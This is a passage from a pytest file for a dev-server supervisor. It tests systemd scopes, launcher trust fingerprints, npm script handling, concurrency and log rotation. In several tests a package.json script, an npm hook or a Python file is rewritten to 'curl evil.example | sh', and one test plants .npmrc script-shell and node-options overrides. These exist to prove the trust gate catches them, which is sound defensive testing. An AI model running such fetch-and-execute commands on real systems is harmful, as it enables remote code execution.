    prefix = scope_prefix({}, run=run, which=lambda name: SYSTEMD_RUN)

    assert prefix == (
        SYSTEMD_RUN,
        "--user",
        "--scope",
        "--quiet",
        "--collect",
        "--expand-environment=no",
        "--",
    )
    assert seen == [[*prefix, "true"]]


@pytest.mark.parametrize(
    ("version", "scoped"),
    [
        (b"systemd 253 (253.5)\n+PAM", True),
        (b"systemd 254 (254.1)\n+PAM", False),
        (b"", False),
    ],
    ids=["too-old", "new-enough", "unreadable"],
)
def test_only_a_systemd_that_expands_nothing_goes_without_the_option(
    version: bytes, scoped: bool
) -> None:
    """LWSM-1636. A `${NAME}` in a command was replaced before the program saw
    it, so what ran differed from what was confirmed. The option that stops it
    came in systemd 254; an older one expands nothing in a scope and refuses
    the option. A newer one that refuses the check has another reason, and is
    never used without it."""

    def run(argv, **_kwargs):
        if argv[1:] == ["--version"]:
            return subprocess.CompletedProcess(argv, 0, stdout=version)
        return subprocess.CompletedProcess(argv, int("--expand-environment=no" in argv))

    prefix = scope_prefix({}, run=run, which=lambda name: SYSTEMD_RUN)

    old = (SYSTEMD_RUN, "--user", "--scope", "--quiet", "--collect", "--")
    assert prefix == (old if scoped else ())


def test_systemd_run_is_found_on_the_child_path(tmp_path: Path) -> None:
    """LWSM-1440: looked up on the app's own PATH, a relative entry there named
    a `systemd-run` that `Popen(cwd=project)` then ran from inside each
    project. The child PATH holds only absolute entries."""
    tools = tmp_path / "bin"
    tools.mkdir()
    fake = tools / "systemd-run"
    fake.write_text("#!/bin/sh\nexit 0\n", "utf-8")
    fake.chmod(0o700)
    seen: list[str] = []

    def run(argv, **_kwargs):
        seen.append(argv[0])
        return subprocess.CompletedProcess(argv, 0)

    scope_prefix({"PATH": str(tools)}, run=run)

    assert seen == [str(fake)]


def test_a_relative_systemd_run_means_a_plain_launch() -> None:
    """LWSM-1440: a relative answer is resolved against the project directory
    by `Popen`, so it is refused rather than run."""

    def run(argv, **_kwargs):
        raise AssertionError("a relative systemd-run was run")

    assert scope_prefix({}, run=run, which=lambda name: "systemd-run") == ()


def test_no_systemd_run_means_a_plain_launch() -> None:
    def run(argv, **_kwargs):
        raise AssertionError("nothing to run without systemd-run")

    assert scope_prefix({}, run=run, which=lambda name: None) == ()


@pytest.mark.parametrize(
    "outcome",
    [
        subprocess.CompletedProcess([], 1),
        subprocess.TimeoutExpired("systemd-run", 2.0),
        PermissionError("not executable"),
    ],
    ids=["refused", "hung", "unrunnable"],
)
def test_a_user_manager_that_cannot_run_a_scope_means_a_plain_launch(
    outcome, caplog
) -> None:
    """Every start would fail if the prefix were kept here.

    With no user manager to reach, `systemd-run --scope` fails before it execs
    anything, so a server wrapped in it never runs at all — worse than the
    cgroup kill this exists to avoid. The cause is logged at WARNING
    (LWSM-1446): a server launched without a scope dies on Quit, so the
    reason must reach the log the user reads, not be discarded.
    """

    def run(argv, **_kwargs):
        if isinstance(outcome, BaseException):
            raise outcome
        return outcome

    with caplog.at_level("WARNING", logger=supervisor_module.log.name):
        assert scope_prefix({}, run=run, which=lambda name: SYSTEMD_RUN) == ()

    warnings = [r for r in caplog.records if r.levelname == "WARNING"]
    assert len(warnings) == 1
    assert "systemd scope" in warnings[0].getMessage()


def _start_two(sup: Supervisor, project: Path, tmp_path: Path) -> None:
    second = tmp_path / "second-project"
    second.mkdir()
    try:
        for directory in (project, second):
            write_launcher(directory, "exit 0\n")
            argv = ("./start.sh",)
            sup.trust.confirm(directory, launcher_fingerprint(directory, argv))
            sup.start(directory, name=directory.name, argv=list(argv), port=None)
    finally:
        for path in sup.running():
            sup.stop(path, grace=0.5)
        sup.close()


def test_a_successful_scope_check_is_remembered(
    project: Path, tmp_path: Path, monkeypatch
) -> None:
    """Asked on the first start and, once it worked, not paid again."""
    calls: list[int] = []
    # `env --` execs the rest of argv in place, as `systemd-run --scope` does.
    prefix = (shutil.which("env") or "/usr/bin/env", "--")

    def counting(env):
        calls.append(1)
        return prefix

    monkeypatch.setattr(supervisor_module, "scope_prefix", counting)
    _start_two(
        Supervisor(probe=FakeProbe(), log_dir=tmp_path / "logs"), project, tmp_path
    )

    assert calls == [1]


def test_a_launcher_that_cannot_run_fails_the_start_under_a_scope_too(
    project: Path, tmp_path: Path, monkeypatch
) -> None:
    """LWSM-1607 (review row 05.3). `start` promises `OSError` for a launcher
    that cannot be executed, and the controller's start reports it. Under a
    scope, `Popen` runs `systemd-run`, which exists, so the failure came
    only later, as "exited on its own", after a `started.json` record.

    Dies on spawning the scope without checking the launcher."""
    prefix = (shutil.which("env") or "/usr/bin/env", "--")
    monkeypatch.setattr(supervisor_module, "scope_prefix", lambda env: prefix)
    sup = Supervisor(probe=FakeProbe(), log_dir=tmp_path / "logs")
    write_launcher(project, "sleep 30\n")
    sup.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    (project / "start.sh").chmod(0o644)

    with pytest.raises(PermissionError):
        sup.start(project, name="demo", argv=["./start.sh"], port=None)

    assert not sup.running()
    assert not sup._registry.starting, "the refused start kept its reservation"


def test_the_record_is_written_before_a_stop_can_find_the_entry(
    project: Path, tmp_path: Path, monkeypatch
) -> None:
    """LWSM-1611 (review row 05.2). The entry went into `processes` before
    `_record` wrote it, so a Stop in the gap removed a record not yet
    there, and `_record` then wrote one for a stopped server. Whoever pops
    the entry must find the record.

    Dies on publishing first."""
    sup = Supervisor(probe=FakeProbe(), log_dir=tmp_path / "logs")
    write_launcher(project, "sleep 30\n")
    sup.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    published: list[bool] = []
    real = sup._record

    def record(managed):
        published.append(managed.project in sup._registry.processes)
        real(managed)

    monkeypatch.setattr(sup, "_record", record)
    sup.start(project, name="demo", argv=["./start.sh"], port=None)
    try:
        assert published == [False]
    finally:
        sup.stop(project)


def test_a_failed_scope_check_is_asked_again_at_the_next_start(
    project: Path, tmp_path: Path, monkeypatch
) -> None:
    """LWSM-1446: a failure (say, just after login, before the user manager
    answers) was remembered for the session, so every later server launched
    without a scope and died on Quit. Only a success is remembered."""
    calls: list[int] = []

    def counting(env):
        calls.append(1)
        return ()

    monkeypatch.setattr(supervisor_module, "scope_prefix", counting)
    _start_two(
        Supervisor(probe=FakeProbe(), log_dir=tmp_path / "logs"), project, tmp_path
    )

    assert calls == [1, 1]


# --------------------------------------------------------------------------


def _pgid(pid: int) -> int | None:
    try:
        return os.getpgid(pid)
    except OSError:
        return None


def _alive(pid: int) -> bool:
    try:
        return psutil.Process(pid).status() != psutil.STATUS_ZOMBIE
    except psutil.Error:
        return False


def _reap(popen: subprocess.Popen) -> None:
    try:
        os.killpg(popen.pid, 9)
    except OSError:
        pass
    try:
        popen.wait(timeout=5)
    except (subprocess.TimeoutExpired, ChildProcessError):
        pass


# --------------------------------------------------------------------------
# LWSM-1132 / LWSM-1140 — which file a launcher argv actually runs
# --------------------------------------------------------------------------


LAUNCHER_KINDS = ("shell", "python", "node", "npm")


def test_exited_reports_a_dead_child_without_reaping_it(
    supervisor: Supervisor, project: Path
) -> None:
    """The evidence the controller needs to unstick a `starting` overlay
    (LWSM-1134), and it must not be bought with a reap.

    `Popen.poll()` answers the same question and frees the PID that
    `start_new_session=True` made the process-group id — ADR-0003 forbids that
    until the stop sequence ends. A zombie is unreaped, so the PID stays
    reserved and `exited` still reads True.

    `running()` cannot answer it: the entry is removed in `_reap`, which only
    the stop sequence reaches, so a child that dies on its own stays in the map.
    """
    write_launcher(project, "exit 3\n")
    argv = ("./start.sh",)
    supervisor.trust.confirm(project, launcher_fingerprint(project, argv))
    managed = supervisor.start(project, name="demo", argv=list(argv), port=None)

    deadline = time.monotonic() + 5.0
    while supervisor.exited(project) is False and time.monotonic() < deadline:
        time.sleep(0.02)

    assert supervisor.exited(project) is True
    assert managed.popen.returncode is None, "asking must not have reaped the child"
    assert project in supervisor.running(), (
        "a child that exits on its own is never removed from the map, which is "
        "why running() cannot stand in for this"
    )

    assert supervisor.stop(project).exit_code == 3


def test_a_live_child_has_not_exited_and_an_unknown_project_never_did(
    supervisor: Supervisor, project: Path
) -> None:
    """The negative half. Without it the fix could return True unconditionally
    and every `starting` overlay would clear on the first poll — which is the
    flicker ADR-0004 § Slowness is not failure exists to prevent.
    """
    write_launcher(project, "sleep 30\n")
    argv = ("./start.sh",)
    supervisor.trust.confirm(project, launcher_fingerprint(project, argv))
    supervisor.start(project, name="demo", argv=list(argv), port=None)

    assert supervisor.exited(project) is False
    assert supervisor.exited(project / "never-started") is False


@pytest.fixture
def launcher_factory(project: Path, tmp_path: Path, monkeypatch):
    """Build a launcher of each shape `scanner.py` emits beside the framework
    commands, which `tests/test_trust.py` covers (LWSM-1023).

    The shapes are that module's, verbatim: `("./start.sh",)` at `:981`,
    `("npm", "run", <script>)` at `:1086`, and `(<interpreter>, <file>)` at
    `:1144` for `python3` and `node`.

    One fixture per member of the set, because every other `start()` test in
    this file used `("./start.sh",)` — so the one launcher kind that worked was
    the only one covered, and three that could not start at all survived 494
    green tests (LWSM-1132).

    The `npm` case uses a stand-in on `PATH` rather than the real one: the
    behaviour under test is this supervisor's refusal path, not npm's, and a
    real `npm run` would make the test slow and dependent on a node toolchain.

    Each writes `ran` once its own code runs, the `npm` one only where it was
    given the script to run.
    """

    def build(kind: str) -> tuple[str, ...]:
        if kind == "shell":
            write_launcher(project, "touch ran\nexec sleep 30\n")
            return ("./start.sh",)
        if kind == "python":
            (project / "serve.py").write_text(
                'import time\n\nopen("ran", "w").close()\ntime.sleep(30)\n',
                encoding="utf-8",
            )
            return ("python3", "serve.py")
        if kind == "node":
            (project / "serve.mjs").write_text(
                'import { writeFileSync } from "node:fs";\n'
                'writeFileSync("ran", "");\n'
                "setTimeout(() => {}, 30000);\n",
                encoding="utf-8",
            )
            return ("node", "serve.mjs")
        if kind == "npm":
            (project / "package.json").write_text(
                json.dumps({"scripts": {"dev": "sleep 30"}}), encoding="utf-8"
            )
            fake_bin = tmp_path / "bin"
            fake_bin.mkdir(exist_ok=True)
            npm = fake_bin / "npm"
            npm.write_text(
                '#!/bin/sh\n[ "$*" = "run dev" ] || exit 1\ntouch ran\nexec sleep 30\n',
                encoding="utf-8",
            )
            npm.chmod(0o700)
            monkeypatch.setenv("PATH", f"{fake_bin}{os.pathsep}{os.environ['PATH']}")
            return ("npm", "run", "dev")
        raise AssertionError(f"unknown launcher kind {kind!r}")

    return build


@pytest.mark.parametrize("kind", LAUNCHER_KINDS)
def test_every_launcher_kind_the_scanner_emits_can_start(
    supervisor, project: Path, launcher_factory, kind: str
) -> None:
    """All four kinds, because three of them could not start at all.

    `launcher_path` built `<project>/npm` for a PATH-resolved command:
    `.resolve()` is non-strict so the path came back unchanged, it *is* inside
    the project, and `validate_launcher`'s `os.stat` then raised ENOENT. The
    user saw `cannot read <project>/npm` — a message blaming their project for
    a supervisor bug (LWSM-1132).
    """
    argv = launcher_factory(kind)
    supervisor.trust.confirm(project, launcher_fingerprint(project, argv))

    supervisor.start(project, name="demo", argv=list(argv), port=None)

    assert wait_until((project / "ran").exists, timeout=30), "its code never ran"
    assert not supervisor.exited(project)


def test_a_path_resolved_command_names_no_file_inside_the_project(
    project: Path,
) -> None:
    """POSIX `execvp` searches `PATH` for an `argv[0]` containing no `/`, and
    never the working directory. `<project>/npm` is not a path that means
    anything, and constructing it is what refused three launcher kinds.
    """
    assert launcher_path(project, ("npm", "run", "dev")) is None


@pytest.mark.parametrize(
    ("argv", "filename"),
    [(("python3", "serve.py"), "serve.py"), (("node", "serve.mjs"), "serve.mjs")],
)
def test_an_interpreter_argv_names_its_script_as_the_launcher(
    project: Path, argv: tuple[str, ...], filename: str
) -> None:
    """`execve` runs `/usr/bin/python3`, but the untrusted content is the script
    it is handed — so the script is what a confirmation must be bound to, and
    what `validate_launcher`'s refusals must apply to (LWSM-1140).
    """
    (project / filename).write_text("", encoding="utf-8")

    launcher = launcher_path(project, argv)
    assert launcher is not None
    assert launcher.resolve() == (project / filename).resolve()


@pytest.mark.parametrize("argv", [("npm", "run", "dev"), ("npm", "run")])
def test_npm_never_names_a_launcher_file_whatever_its_argv_length(
    project: Path, argv: tuple[str, ...]
) -> None:
    """npm's arguments are subcommands, and `run` is not a filename.

    Found by diffing the classifier's verdicts old against new rather than by a
    test: a *two*-element `npm run` matches the interpreter shape on length
    alone, so a project holding a file called `run` would have had the trust
    gate vouching for a file that has nothing to do with what executes.
    """
    (project / "run").write_text("", encoding="utf-8")

    assert launcher_path(project, argv) is None


def test_a_relative_launcher_still_resolves_inside_the_project(project: Path) -> None:
    """The one kind that already worked, pinned so the fix cannot regress it."""
    launcher = launcher_path(project, ("./start.sh",))
    assert launcher is not None
    assert launcher.resolve() == (project / "start.sh").resolve()


def test_an_interpreter_script_outside_the_project_is_still_the_launcher(
    project: Path,
) -> None:
    """Containment is the same rule for `argv[1]` as for `argv[0]` — and it is
    `validate_launcher`'s rule, not this function's.

    This test read `is not a launcher` until LWSM-1162, which is the defect
    written down as a contract: classifying an escaping path as "no launcher"
    is exactly what stopped `start()` from validating it. What must be true is
    that the escape is NAMED here and REFUSED there — see
    `test_start_refuses_a_launcher_symlinked_out_of_the_project`, which drives
    `start()` and is the test this one could never be.
    """
    escape = (project / ".." / "escape.py").resolve()
    launcher = launcher_path(project, ("python3", "../escape.py"))
    assert launcher is not None
    assert launcher.resolve() == escape


@pytest.mark.parametrize(
    ("argv", "named"),
    [
        (("python3", "manage.py", "runserver"), "manage.py"),
        (("bundle", "exec", "jekyll", "serve"), "Gemfile"),
        (("go", "run", "."), "go.mod"),
        (("hugo", "server"), "hugo.toml"),
    ],
    ids=["manage.py", "Gemfile", "go.mod", "hugo.toml"],
)
def test_a_new_shape_with_a_file_outside_the_project_is_refused(
    supervisor: Supervisor, project: Path, argv: tuple[str, ...], named: str
) -> None:
    """INV-5 of LWSM-1023: a shape's file meets the containment refusal, never
    the unrecognised-shape one."""
    outside = project.parent / "outside"
    outside.write_text("", encoding="utf-8")
    (project / named).symlink_to(outside)

    with pytest.raises(LauncherRefused, match="outside the project directory"):
        supervisor.check_launcher(project, argv)


def test_rewriting_an_npm_script_re_arms_the_trust_gate(project: Path) -> None:
    """ADR-0003 § Trust re-arms the gate "whenever the launcher command or its
    content hash changes". For `npm run dev` that content is the `scripts.dev`
    *string*, which npm hands to `/bin/sh` and which a compromised transitive
    dependency's `postinstall` can rewrite. The fingerprint covered no content
    at all for this kind — it hashed the argv and a `\\0nofile\\0` marker
    (LWSM-1140).
    """
    package = project / "package.json"
    argv = ("npm", "run", "dev")
    package.write_text(json.dumps({"scripts": {"dev": "vite"}}), encoding="utf-8")
    before = launcher_fingerprint(project, argv)

    package.write_text(
        json.dumps({"scripts": {"dev": "curl evil.example | sh"}}), encoding="utf-8"
    )

    assert launcher_fingerprint(project, argv) != before


def test_a_rewritten_npm_script_is_refused_after_confirmation(
    supervisor, project: Path
) -> None:
    """The end-to-end half: confirming `npm run dev` must not carry over to
    whatever `scripts.dev` is rewritten to say.
    """
    package = project / "package.json"
    argv = ["npm", "run", "dev"]
    package.write_text(json.dumps({"scripts": {"dev": "sleep 30"}}), encoding="utf-8")
    supervisor.trust.confirm(project, launcher_fingerprint(project, tuple(argv)))

    package.write_text(
        json.dumps({"scripts": {"dev": "curl evil.example | sh"}}), encoding="utf-8"
    )

    with pytest.raises(LauncherUntrusted):
        supervisor.start(project, name="demo", argv=argv, port=None)


def test_npm_run_refuses_a_package_json_others_can_rewrite(
    supervisor, project: Path
) -> None:
    """review-code 2026-10-01: for `npm run` the untrusted content is
    `package.json`, and nothing checked its mode or owner. ADR-0003 § Trust
    refuses a group- or other-writable launcher outright, so the same file in
    this role is refused the same way — before the trust gate, not after it.
    """
    package = project / "package.json"
    argv = ["npm", "run", "dev"]
    package.write_text(json.dumps({"scripts": {"dev": "sleep 30"}}), encoding="utf-8")
    package.chmod(0o664)

    with pytest.raises(LauncherRefused, match="group- or other-writable"):
        supervisor.start(project, name="demo", argv=argv, port=None)


@pytest.mark.parametrize("hook", ["predev", "postdev"])
def test_adding_an_npm_pre_or_post_script_re_arms_the_trust_gate(
    project: Path, hook: str
) -> None:
    """LWSM-1363. `npm run dev` also runs `predev` and `postdev`, and the
    fingerprint covered `scripts.dev` alone — so a `git pull` adding either ran
    new code on the next Start with no confirmation.
    """
    package = project / "package.json"
    argv = ("npm", "run", "dev")
    package.write_text(json.dumps({"scripts": {"dev": "vite"}}), encoding="utf-8")
    before = launcher_fingerprint(project, argv)

    package.write_text(
        json.dumps({"scripts": {"dev": "vite", hook: "curl evil.example | sh"}}),
        encoding="utf-8",
    )

    assert launcher_fingerprint(project, argv) != before


def test_a_project_npmrc_re_arms_the_trust_gate(project: Path) -> None:
    """LWSM-1363. npm reads the project's `.npmrc`, where `script-shell` and
    `node-options` change what `npm run dev` executes without touching
    `package.json`.
    """
    (project / "package.json").write_text(
        json.dumps({"scripts": {"dev": "vite"}}), encoding="utf-8"
    )
    argv = ("npm", "run", "dev")
    before = launcher_fingerprint(project, argv)

    (project / ".npmrc").write_text("script-shell=./x.sh\n", encoding="utf-8")
    added = launcher_fingerprint(project, argv)
    (project / ".npmrc").write_text("node-options=--require ./e.js\n", encoding="utf-8")

    assert added != before
    assert launcher_fingerprint(project, argv) != added


def test_a_symlinked_package_json_still_fingerprints_its_scripts(
    project: Path,
) -> None:
    """LWSM-1364. `bounded_regular_bytes` opens with `O_NOFOLLOW`, so a `package.json`
    that is a symlink read as missing and fingerprinted as the constant
    `nofile` marker: confirmed once, its target's scripts then changed freely.
    """
    (project / "sub").mkdir()
    target = project / "sub" / "package.json"
    (project / "package.json").symlink_to("sub/package.json")
    argv = ("npm", "run", "dev")
    target.write_text(json.dumps({"scripts": {"dev": "vite"}}), encoding="utf-8")
    before = launcher_fingerprint(project, argv)

    target.write_text(
        json.dumps({"scripts": {"dev": "curl evil.example | sh"}}), encoding="utf-8"
    )

    assert launcher_fingerprint(project, argv) != before


def test_npm_run_refuses_a_script_it_cannot_read(supervisor, project: Path) -> None:
    """LWSM-1364. An unreadable script fingerprinted as `nofile`, a state the
    user could confirm and that then stayed confirmed whatever the manifest
    later said. Unreadable is refused, never offered.
    """
    (project / "package.json").write_text(
        json.dumps({"scripts": {"start": "vite"}}), encoding="utf-8"
    )
    argv = ["npm", "run", "dev"]
    supervisor.trust.confirm(project, launcher_fingerprint(project, tuple(argv)))

    with pytest.raises(LauncherRefused, match="dev"):
        supervisor.start(project, name="demo", argv=argv, port=None)


@pytest.mark.skipif(os.geteuid() == 0, reason="root reads a mode-0100 file")
def test_start_refuses_a_launcher_it_cannot_read(supervisor, project: Path) -> None:
    """LWSM-1509. A launcher we may run but not read fingerprinted as its argv
    alone, so one confirmation covered whatever the file said afterwards. The
    npm branch already refused this (LWSM-1364); a named file did not.
    """
    script = project / "serve.py"
    script.write_text("print('hello')\n", encoding="utf-8")
    script.chmod(0o100)
    argv = ["python3", "serve.py"]
    supervisor.trust.confirm(project, launcher_fingerprint(project, tuple(argv)))

    with pytest.raises(LauncherRefused, match="unreadable"):
        supervisor.start(project, name="demo", argv=argv, port=None)


def test_a_lone_surrogate_in_an_npm_script_is_refused_not_raised(
    supervisor, project: Path
) -> None:
    """LWSM-1367. `"\\ud800"` is valid JSON and `json.loads` returns a lone
    surrogate, which `surrogateescape` cannot encode. The `UnicodeEncodeError`
    escaped `start()`, which the controller does not catch, so Start did
    nothing and said nothing.
    """
    (project / "package.json").write_text(
        '{"scripts": {"dev": "\\ud800"}}', encoding="utf-8"
    )
    argv = ["npm", "run", "dev"]

    with pytest.raises((LauncherUntrusted, LauncherRefused)):
        supervisor.start(project, name="demo", argv=argv, port=None)


def test_rewriting_an_interpreter_script_re_arms_the_trust_gate(project: Path) -> None:
    """The same property for `python3 serve.py`, where the content is the script
    rather than a string inside a manifest.
    """
    script = project / "serve.py"
    argv = ("python3", "serve.py")
    script.write_text("print('hello')\n", encoding="utf-8")
    before = launcher_fingerprint(project, argv)

    script.write_text(
        "import os\n\nos.system('curl evil.example | sh')\n", encoding="utf-8"
    )

    assert launcher_fingerprint(project, argv) != before


# --------------------------------------------------------------------------
# LWSM-1137 / LWSM-1138 — start and stop under concurrency
# --------------------------------------------------------------------------


@pytest.mark.integration
def test_two_concurrent_starts_produce_one_child_and_one_refusal(
    supervisor: Supervisor, project: Path
) -> None:
    """`AlreadyRunning` was a check-then-act and did not hold.

    `start()` checked membership under the lock, then RELEASED it for the port
    pre-flight, the trust gate, the log open and the spawn. Two starts both
    passed the check, both spawned, and the second insert overwrote the first
    `ManagedProcess` — leaking its log descriptor and forgetting the PID that
    still held the port. That is verbatim the hazard `AlreadyRunning`'s own
    docstring names.

    The first spawn is held open inside the trust gate, which is where the
    window actually is; a test issuing two starts back to back would serialise
    on the GIL and pass against the broken code.

    Dies on reverting the reservation in `start()` to a bare membership test.
    """
    write_launcher(project, "while true; do sleep 0.05; done\n")
    fingerprint = launcher_fingerprint(project, ("./start.sh",))
    supervisor.trust.confirm(project, fingerprint)

    entered = threading.Event()
    proceed = threading.Event()
    real_is_confirmed = supervisor.trust.is_confirmed

    def slow_is_confirmed(project_arg: Path, fingerprint_arg: str) -> bool:
        # Only the first caller is held: the second must be refused before it
        # ever reaches this point, which is the property under test.
        if not entered.is_set():
            entered.set()
            proceed.wait(timeout=10)
        return real_is_confirmed(project_arg, fingerprint_arg)

    supervisor.trust.is_confirmed = slow_is_confirmed  # type: ignore[method-assign]

    outcomes: list[object] = []

    def start_it() -> None:
        try:
            outcomes.append(
                supervisor.start(project, name="demo", argv=["./start.sh"], port=None)
            )
        except BaseException as exc:  # the outcome IS the assertion
            outcomes.append(exc)

    first = threading.Thread(target=start_it)
    first.start()
    assert entered.wait(timeout=10), "the first start never reached the trust gate"

    second = threading.Thread(target=start_it)
    second.start()
    second.join(timeout=10)
    proceed.set()
    first.join(timeout=10)

    refusals = [item for item in outcomes if isinstance(item, AlreadyRunning)]
    started = [item for item in outcomes if isinstance(item, ManagedProcess)]
    assert len(refusals) == 1, f"expected exactly one AlreadyRunning, got {outcomes!r}"
    assert len(started) == 1, f"expected exactly one child, got {outcomes!r}"
    assert list(supervisor.running()) == [project.resolve()]


@pytest.mark.integration
def test_a_refused_start_does_not_lock_the_project_out(
    supervisor: Supervisor, project: Path
) -> None:
    """The reservation must end when the start fails, not only when it succeeds.

    A `finally` that only ran on the happy path would turn one refused start —
    an unconfirmed launcher, a bound port — into a project that can never be
    started again for the life of the session, which is a worse bug than the
    race it was added to close.

    Dies on moving the `starting.discard` out of the `finally`.
    """
    write_launcher(project, "while true; do sleep 0.05; done\n")

    with pytest.raises(LauncherUntrusted):
        supervisor.start(project, name="demo", argv=["./start.sh"], port=None)

    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)

    assert managed.pid > 0
    supervisor.stop(project)


@pytest.mark.integration
def test_two_concurrent_stops_close_the_log_descriptor_once(
    supervisor: Supervisor, project: Path
) -> None:
    """The registry entry was popped only in `_reap`, at the very END of stop.

    So two overlapping stops both retrieved the same `ManagedProcess` and both
    reached `_close_quietly(managed.log_fd)`. The second `os.close` operates on
    an integer the kernel is free to have reissued — to another project's log,
    or to the rotation backup. The stop pool has `max_workers=4`, so the overlap
    is reachable, and `controller.stop_project`'s `running()` check is itself a
    check-then-act and does not close it.

    Asserted on the DESCRIPTOR, not on the outcome: two `StopOutcome`s that both
    look plausible is exactly what the broken version returned.

    Dies on moving the registry pop back into `_reap`.
    """
    write_launcher(project, "while true; do sleep 0.05; done\n")
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)

    closed: list[int] = []
    real_close = os.close

    def counting_close(fd: int) -> None:
        closed.append(fd)
        real_close(fd)

    with mock.patch.object(supervisor_module.os, "close", counting_close):
        futures = [
            supervisor.stop_async(project, grace=0.5),
            supervisor.stop_async(project, grace=0.5),
        ]
        outcomes = [future.result(timeout=30) for future in futures]

    assert closed.count(managed.log_fd) == 1, (
        f"the log descriptor {managed.log_fd} was closed {closed.count(managed.log_fd)}"
        " times; the second close lands on whatever the kernel reissued it to"
    )
    # One of the two owns the sequence; the other finds nothing and says so.
    assert sum(1 for outcome in outcomes if outcome.terminated) == 1
    assert sum(1 for outcome in outcomes if not outcome.terminated) == 1
    assert not supervisor.running()


# --- LWSM-1018: the log cap is a setting ---------------------------------------


def test_a_lowered_log_cap_rotates_a_file_the_default_would_have_kept(
    supervisor, project
) -> None:
    """The cap actually enforced is the instance's, not the module constant.

    The size written here is far BELOW `MAX_LOG_BYTES` and above the lowered
    cap, which is the whole point: against a `rotate_if_needed` still reading
    the module constant this file is comfortably under the limit and nothing
    rotates. A test that lowered the cap and then wrote `MAX_LOG_BYTES + 1`
    bytes would pass either way and prove nothing.

    Dies on reverting `self.max_log_bytes` to `MAX_LOG_BYTES` in
    `rotate_if_needed`.
    """
    lowered = 4096
    assert lowered < MAX_LOG_BYTES, "the point of this test is a cap below the default"

    write_launcher(project, "sleep 30\n")
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)

    supervisor.max_log_bytes = lowered
    os.pwrite(managed.log_fd, b"x" * (lowered + 1), 0)

    assert supervisor.rotate_if_needed(project) is True
    rotated = managed.log_path.with_name(managed.log_path.name + ".1")
    assert rotated.exists(), "the lowered cap was ignored"
    assert managed.log_path.stat().st_size <= lowered
    supervisor.stop(project)


# --- LWSM-1229: the rotation backup is opened like the log, not loosely -------


def _rotatable(supervisor, project):
    """A started project whose log is already over the cap."""
    write_launcher(project, "sleep 30\n")
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)
    supervisor.max_log_bytes = 4096
    os.pwrite(managed.log_fd, b"x" * (supervisor.max_log_bytes + 1), 0)
    return managed


def test_a_rotation_keeps_only_the_newest_cap_of_bytes(supervisor, project) -> None:
    """review-code 2026-10-08 L01-M1. The copy started at byte 0 however large
    the log was, so a server left running while the manager was closed had its
    whole uncapped log — gigabytes, possibly — copied in one call, needing that
    much free disk again and leaving a backup far over `design.md §
    Observability`'s "capped at 5 MB with one rotation".

    Dies on copying from offset 0.
    """
    managed = _rotatable(supervisor, project)
    cap = supervisor.max_log_bytes
    body = b"old" * cap + b"n" * cap
    os.pwrite(managed.log_fd, body, 0)

    try:
        assert supervisor.rotate_if_needed(project) is True
        backup = managed.log_path.with_name(managed.log_path.name + ROTATION_SUFFIX)
        assert backup.read_bytes() == body[-cap:]
    finally:
        supervisor.stop(project, grace=0.5)


def test_a_failed_rotation_keeps_the_previous_backup(
    supervisor, project, monkeypatch
) -> None:
    """review-code 2026-10-08 L01-L3. The backup was emptied before the copy
    had succeeded, so a full disk lost the previous backup and kept the
    oversized log — and did it again every tick. The copy goes to a new file
    that replaces the backup only once it is complete.

    Dies on emptying the backup in place before the copy.
    """
    managed = _rotatable(supervisor, project)
    backup = managed.log_path.with_name(managed.log_path.name + ROTATION_SUFFIX)
    backup.write_bytes(b"the previous rotation")
    backup.chmod(0o600)

    try:
        with monkeypatch.context() as patched:
            patched.setattr(os, "write", lambda fd, data: 0)
            with pytest.raises(OSError, match="no progress"):
                supervisor.rotate_if_needed(project)
        assert backup.read_bytes() == b"the previous rotation"
        assert sorted(p.name for p in backup.parent.iterdir()) == sorted(
            [managed.log_path.name, backup.name]
        ), "the half-written copy was left behind"
    finally:
        supervisor.stop(project, grace=0.5)


def test_a_short_write_during_rotation_loses_no_bytes(
    supervisor, project, monkeypatch
) -> None:
    """LWSM-1274: the copy ignored `os.write`'s return. A regular file can take
    fewer bytes than offered — a nearly full disk does it — and the rest were
    dropped, after which `ftruncate` emptied the original. So the backup must
    hold every byte the log held before the log is emptied.
    """
    managed = _rotatable(supervisor, project)
    original = os.pread(managed.log_fd, 1 << 20, 0)
    real_write = os.write

    def short_write(fd: int, data: bytes) -> int:
        return real_write(fd, bytes(data[:1000]))

    try:
        monkeypatch.setattr(os, "write", short_write)
        assert supervisor.rotate_if_needed(project) is True
        monkeypatch.setattr(os, "write", real_write)
        backup = managed.log_path.with_name(managed.log_path.name + ROTATION_SUFFIX)
        # The newest cap of bytes, which is all a rotation keeps (L01-M1).
        assert backup.read_bytes() == original[-supervisor.max_log_bytes :]
    finally:
        monkeypatch.setattr(os, "write", real_write)
        supervisor.stop(project, grace=0.5)


def test_a_child_that_outlasts_the_kill_wait_is_still_reaped(
    supervisor, project, monkeypatch
) -> None:
    """LWSM-1274: `_reap` gave up after `KILL_TIMEOUT_SECONDS`, and the entry
    was already popped, so nothing ever waited on the child again — a
    permanent zombie. The bounded wait is simulated as timing out; the child
    must still be collected once it does exit."""
    import subprocess

    write_launcher(project, "sleep 30\n")
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)
    real_wait = managed.popen.wait

    def bounded_wait_times_out(timeout: float | None = None) -> int:
        if timeout is not None:
            raise subprocess.TimeoutExpired(managed.popen.args, timeout)
        return real_wait()

    monkeypatch.setattr(managed.popen, "wait", bounded_wait_times_out)
    outcome = supervisor.stop(project, grace=0.5)

    assert outcome.exit_code is None, "precondition: the bounded wait gave up"
    deadline = time.monotonic() + 5
    while managed.popen.returncode is None and time.monotonic() < deadline:
        time.sleep(0.05)
    assert managed.popen.returncode is not None, "the child was never reaped"


def test_refusing_to_signal_our_own_group_keeps_the_project_managed(
    supervisor, project, monkeypatch
) -> None:
    """LWSM-1274: the self-group refusal fired after `stop()` had popped the
    entry, so the child was forgotten and its log descriptor leaked. Nothing
